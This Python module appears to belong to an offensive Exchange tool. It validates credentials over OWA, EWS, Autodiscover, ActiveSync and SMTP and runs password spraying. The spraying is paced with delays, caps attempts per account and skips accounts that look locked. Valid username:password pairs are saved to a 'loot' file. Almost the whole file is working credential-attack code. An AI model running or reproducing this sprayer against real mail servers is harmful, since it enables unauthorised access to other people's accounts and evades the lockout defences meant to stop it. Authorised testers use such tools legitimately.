"""Credential validation and password spraying with lockout protection."""

from __future__ import annotations

import time
from dataclasses import dataclass, field
from typing import Callable, Sequence

from .activesync import ActiveSyncClient
from .core import (
    UI,
    Credential,
    ExDumperError,
    Target,
    TransportError,
    Workspace,
    get_ui,
)
from .http import ExchangeSession
from .owa import OwaClient
from .smtp import SmtpClient
from .utils import jitter_sleep


@dataclass
class ValidationResult:
    valid: bool
    protocol: str
    username: str
    detail: str = ""
    password: str = ""

    def to_dict(self) -> dict:
        return {
            "valid": self.valid,
            "protocol": self.protocol,
            "username": self.username,
            "detail": self.detail,
            "password": self.password,
        }


def validate_owa(target: Target, credential: Credential, ui: UI | None = None) -> ValidationResult:
    session = ExchangeSession(target, credential=None, ui=ui)
    try:
        client = OwaClient(session, target, ui=ui)
        result = client.login(credential)
        if result.success:
            return ValidationResult(True, "owa", credential.account, "FBA cookies issued", credential.password or "")
        return ValidationResult(False, "owa", credential.account, f"reason={result.reason or '?'}")
    except TransportError as exc:
        return ValidationResult(False, "owa", credential.account, str(exc))
    finally:
        session.close()


def validate_ews(target: Target, credential: Credential, ui: UI | None = None) -> ValidationResult:
    session = ExchangeSession(target, credential, ui=ui)
    try:
        response = session.get(target.ews_url, allow_redirects=False, retries=0)
        if response.status in (200, 405, 500):
            return ValidationResult(True, "ews", credential.account, f"HTTP {response.status}", credential.password or "")
        return ValidationResult(False, "ews", credential.account, f"HTTP {response.status}")
    except TransportError as exc:
        return ValidationResult(False, "ews", credential.account, str(exc))
    finally:
        session.close()


def validate_autodiscover(target: Target, credential: Credential, ui: UI | None = None) -> ValidationResult:
    session = ExchangeSession(target, credential, ui=ui)
    try:
        response = session.post(
            target.autodiscover_url,
            data=(
                '<?xml version="1.0" encoding="utf-8"?>'
                '<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006">'
                f"<Request><EMailAddress>{credential.upn}</EMailAddress>"
                "<AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a"
                "</AcceptableResponseSchema></Request></Autodiscover>"
            ).encode(),
            headers={"Content-Type": "text/xml; charset=utf-8"},
            allow_redirects=False,
        )
        if response.status in (200, 302):
            return ValidationResult(True, "autodiscover", credential.account, f"HTTP {response.status}", credential.password or "")
        return ValidationResult(False, "autodiscover", credential.account, f"HTTP {response.status}")
    except TransportError as exc:
        return ValidationResult(False, "autodiscover", credential.account, str(exc))
    finally:
        session.close()


def validate_activesync(target: Target, credential: Credential, ui: UI | None = None) -> ValidationResult:
    session = ExchangeSession(target, credential, ui=ui)
    try:
        client = ActiveSyncClient(session, target, ui=ui)
        ok, detail = client.probe()
        return ValidationResult(ok, "activesync", credential.account, detail, credential.password or "")
    except TransportError as exc:
        return ValidationResult(False, "activesync", credential.account, str(exc))
    finally:
        session.close()


def validate_smtp(target: Target, credential: Credential, ui: UI | None = None, port: int | None = None) -> ValidationResult:
    host, default_port = target.smtp_host
    client = SmtpClient(host, port or default_port, timeout=15, ui=ui)
    try:
        client.connect()
        client.ehlo()
        ok = client.authenticate(credential)
        return ValidationResult(ok, "smtp", credential.account, "AUTH accepted" if ok else "AUTH rejected", credential.password or "")
    except (TransportError, ExDumperError) as exc:
        return ValidationResult(False, "smtp", credential.account, str(exc))
    finally:
        client.close()


VALIDATORS: dict[str, Callable[..., ValidationResult]] = {
    "owa": validate_owa,
    "ews": validate_ews,
    "autodiscover": validate_autodiscover,
    "activesync": validate_activesync,
    "smtp": validate_smtp,
}


def validate(target: Target, credential: Credential, protocols: Sequence[str], ui: UI | None = None) -> list[ValidationResult]:
    results = []
    for protocol in protocols:
        validator = VALIDATORS.get(protocol.lower())
        if validator is None:
            continue
        results.append(validator(target, credential, ui))
    return results


@dataclass
class SprayStats:
    users: int = 0
    attempts: int = 0
    valid: list[ValidationResult] = field(default_factory=list)
    locked: set[str] = field(default_factory=set)
    failures: int = 0
    started: float = field(default_factory=time.time)

    @property
    def elapsed(self) -> float:
        return time.time() - self.started


class Sprayer:
    """Password spraying with per-account attempt caps and global backoff."""

    def __init__(
        self,
        target: Target,
        users: Sequence[str],
        passwords: Sequence[str],
        *,
        protocol: str = "owa",
        domain: str = "",
        delay: float = 30.0,
        jitter: float = 0.0,
        attempts_per_user: int = 2,
        stop_after_failures: int = 0,
        ui: UI | None = None,
        workspace: Workspace | None = None,
        callback: Callable[[ValidationResult], None] | None = None,
    ) -> None:
        self.target = target
        self.users = [u for u in users if u.strip()]
        self.passwords = [p for p in passwords if p is not None]
        self.protocol = protocol
        self.domain = domain
        self.delay = delay
        self.jitter = jitter
        self.attempts_per_user = max(1, attempts_per_user)
        self.stop_after_failures = stop_after_failures
        self.ui = ui or get_ui()
        self.workspace = workspace
        self.callback = callback
        self.stats = SprayStats(users=len(self.users))

    def run(self) -> SprayStats:
        validator = VALIDATORS.get(self.protocol.lower())
        if validator is None:
            raise ExDumperError(f"unsupported spray protocol: {self.protocol}")
        self.ui.info(
            f"spraying {len(self.users)} users with {len(self.passwords)} password(s) over {self.protocol} "
            f"(delay {self.delay}s, max {self.attempts_per_user} attempt(s)/user)"
        )
        attempts: dict[str, int] = {}
        for password in self.passwords:
            for user in self.users:
                if user in self.stats.locked:
                    continue
                if attempts.get(user, 0) >= self.attempts_per_user:
                    continue
                attempts[user] = attempts.get(user, 0) + 1
                credential = Credential(username=user, password=password, domain=self.domain or None)
                result = validator(self.target, credential, self.ui)
                self.stats.attempts += 1
                if result.valid:
                    self.stats.valid.append(result)
                    self.ui.good(f"VALID {result.username}:{password} ({self.protocol})")
                    if self.workspace:
                        self.workspace.save_text(
                            "valid_credentials.txt",
                            f"{result.username}:{password}:{self.protocol}\n",
                            subdir="loot",
                        )
                        self.workspace.record("spray.valid", username=result.username, protocol=self.protocol)
                else:
                    self.stats.failures += 1
                    if _looks_like_lockout(result.detail):
                        self.stats.locked.add(user)
                        self.ui.warn(f"account locked or throttled: {user}")
                    if self.callback:
                        self.callback(result)
                if self.stop_after_failures and self.stats.failures >= self.stop_after_failures:
                    self.ui.warn("stopping: failure threshold reached")
                    return self.stats
                jitter_sleep(self.delay, self.jitter)
        return self.stats


def _looks_like_lockout(detail: str) -> bool:
    lowered = (detail or "").lower()
    return any(token in lowered for token in ("locked", "lockout", "775", "account is locked"))


def load_users(path: str) -> list[str]:
    users = []
    with open(path, "r", encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            line = line.strip()
            if line and not line.startswith("#"):
                users.append(line.split(",")[0].strip())
    return users
